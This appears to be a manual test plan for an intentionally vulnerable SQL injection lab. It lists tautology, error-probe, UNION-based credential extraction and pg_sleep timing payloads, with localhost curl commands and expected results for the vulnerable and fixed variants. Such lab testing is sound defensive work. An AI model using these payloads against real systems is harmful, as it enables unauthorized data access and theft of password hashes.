# SQL Injection Manual Tests

Endpoint: `GET /api/v1/labs/sqli/products?search=`

No authentication. Do not use the storefront box or `GET /api/v1/products`:
that core route is parameterized and is only a negative control (SQLI-00).

`LIKE` on PostgreSQL is case-sensitive. Use `Keyboard`.

| ID | Action | Vulnerable expected | Fixed expected |
| --- | --- | --- | --- |
| SQLI-00 | `GET /api/v1/products?search=%' OR 1=1 -- ` (core, not the lab). | HTTP 200, empty list. | HTTP 200, empty list. |
| SQLI-01 | `search=%' OR 1=1 -- ` | HTTP 200 and all three catalog names: Packet Sniffer Pro, Mechanical Security Keyboard, Zero Trust Coffee Mug. | HTTP 200, `[]`. The fragment is data. |
| SQLI-02 | `search=Keyboard` | HTTP 200, only Mechanical Security Keyboard. | HTTP 200, the same single product. |
| SQLI-03 | `search='` | HTTP 500, body contains `database error` and the SQL syntax error. | HTTP 200, `[]`. No database error. |
| SQLI-04 | `search=%' UNION SELECT id, email, password_hash, '0', display_name, 'sqli' FROM users -- ` | HTTP 200. One row has `name=demo@example.com` and `description` starting with `pbkdf2_sha256`. Catalog rows are still present. | HTTP 200, `[]`. Response body has neither `demo@example.com` nor `pbkdf2_sha256`. |
| SQLI-05 | `search=NoSuchProductXYZ` | HTTP 200, `[]`. | HTTP 200, `[]`. |
| SQLI-06 | Omit `search`, or `search=` empty. | HTTP 200, all three catalog products. | HTTP 200, the same three products. |

SQLI-07 is optional and is not part of `make test-sqli`. A timing payload such as
`%' OR pg_sleep(5) IS NOT NULL -- ` can delay the vulnerable variant because the
database role may call `pg_sleep`. The fixed variant has no expression to evaluate
and returns immediately. It was not used as a pass/fail check.

## Reproduction

1. Start the vulnerable variant:

```bash
docker compose -f compose.yaml -f vulnerabilities/sqli/vulnerable/compose.yaml \
  -p sqli-vulnerable up -d --build db api
```

2. Normal search (SQLI-02), expect one product:

```bash
curl -sS -g -G "http://localhost:8000/api/v1/labs/sqli/products" \
  --data-urlencode "search=Keyboard"
```

3. Tautology (SQLI-01), expect three products:

```bash
curl -sS -g -G "http://localhost:8000/api/v1/labs/sqli/products" \
  --data-urlencode "search=%' OR 1=1 -- "
```

4. Quote (SQLI-03), expect HTTP 500:

```bash
curl -sS -g -D- -o /tmp/sqli-quote.json -G "http://localhost:8000/api/v1/labs/sqli/products" \
  --data-urlencode "search='"
```

5. UNION (SQLI-04), expect `demo@example.com` in the body:

```bash
curl -sS -g -G "http://localhost:8000/api/v1/labs/sqli/products" \
  --data-urlencode "search=%' UNION SELECT id, email, password_hash, '0', display_name, 'sqli' FROM users -- "
```

6. Repeat against the fixed override
   (`vulnerabilities/sqli/fixed/compose.yaml`, project name `sqli-fixed`).
   SQLI-01 and SQLI-04 return `[]`, SQLI-03 returns HTTP 200, SQLI-02 is unchanged.

The same oracle is `python3 vulnerabilities/sqli/poc/exploit.py`
(exit 0 vulnerable, exit 1 blocked) and `make test-sqli`.
